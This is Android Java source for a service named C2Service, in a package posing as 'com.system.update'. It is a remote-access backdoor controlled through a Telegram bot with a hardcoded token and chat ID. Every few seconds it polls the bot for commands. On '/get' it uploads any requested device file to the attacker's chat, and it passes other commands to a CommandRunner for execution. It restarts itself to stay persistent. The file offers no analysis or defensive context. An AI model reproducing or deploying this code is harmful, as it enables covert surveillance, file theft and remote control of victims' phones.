package com.system.update;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import java.io.File;
import java.util.concurrent.*;
import okhttp3.*;

public class C2Service extends Service {
    private static final String BOT_TOKEN = "9247704307:AAEZ8bcEcqf9U6lxtGq5FV4Eg46h-BdcemE";
    private static final String CHAT_ID = "8822299332";
    private static final String API = "https://api.telegram.org/bot" + BOT_TOKEN + "/";
    private static C2Service instance;
    private ScheduledExecutorService sch;
    private OkHttpClient client;
    private long last = 0;
    private volatile boolean run = true;

    @Override public void onCreate() {
        super.onCreate(); instance = this;
        client = new OkHttpClient.Builder().connectTimeout(15, TimeUnit.SECONDS).readTimeout(20, TimeUnit.SECONDS).build();
        sch = Executors.newScheduledThreadPool(2);
        sch.scheduleWithFixedDelay(this::poll, 0, 3, TimeUnit.SECONDS);
    }
    public static void sendFromBg(String text) { if (instance != null) instance.send(text); }

    private String get(String u) {
        try { Request r = new Request.Builder().url(u).get().build();
            try (Response x = client.newCall(r).execute()) { return x.body()!=null?x.body().string():""; }
        } catch (Exception e) { return ""; }
    }
    private void send(String t) {
        try { RequestBody b = new FormBody.Builder().add("chat_id", CHAT_ID).add("text", t).build();
            Request r = new Request.Builder().url(API+"sendMessage").post(b).build();
            client.newCall(r).execute().close();
        } catch (Exception e) {}
    }
    private void sendFile(String path) {
        try {
            File f = new File(path);
            if (!f.exists()) { send("[-] not found: " + path); return; }
            RequestBody body = new MultipartBody.Builder().setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT_ID)
                .addFormDataPart("document", f.getName(), RequestBody.create(f, MediaType.parse("application/octet-stream")))
                .build();
            Request req = new Request.Builder().url(API + "sendDocument").post(body).build();
            client.newCall(req).execute().close();
        } catch (Exception e) { send("[-] " + e.getMessage()); }
    }
    private void poll() {
        if (!run) return;
        try {
            String r = get(API+"getUpdates?offset="+(last+1)+"&timeout=30");
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("\"update_id\":(\\d+).*?\"text\":\"(.*?)\"").matcher(r);
            while (m.find()) {
                last = Long.parseLong(m.group(1));
                String cmd = m.group(2).replace("\\n","\n").replace("\\\"","\"");
                if (cmd.startsWith("/get ")) sendFile(cmd.substring(5).trim());
                else if (cmd.equals("/start")) send("Bot active. ID=" + Build.MODEL);
                else if (cmd.equals("/info")) send(CommandRunner.run("info", this));
                else send(CommandRunner.run(cmd, this));
            }
        } catch (Exception e) {}
    }
    @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }
    @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { run=false; if (sch!=null) sch.shutdownNow(); super.onDestroy(); }
}
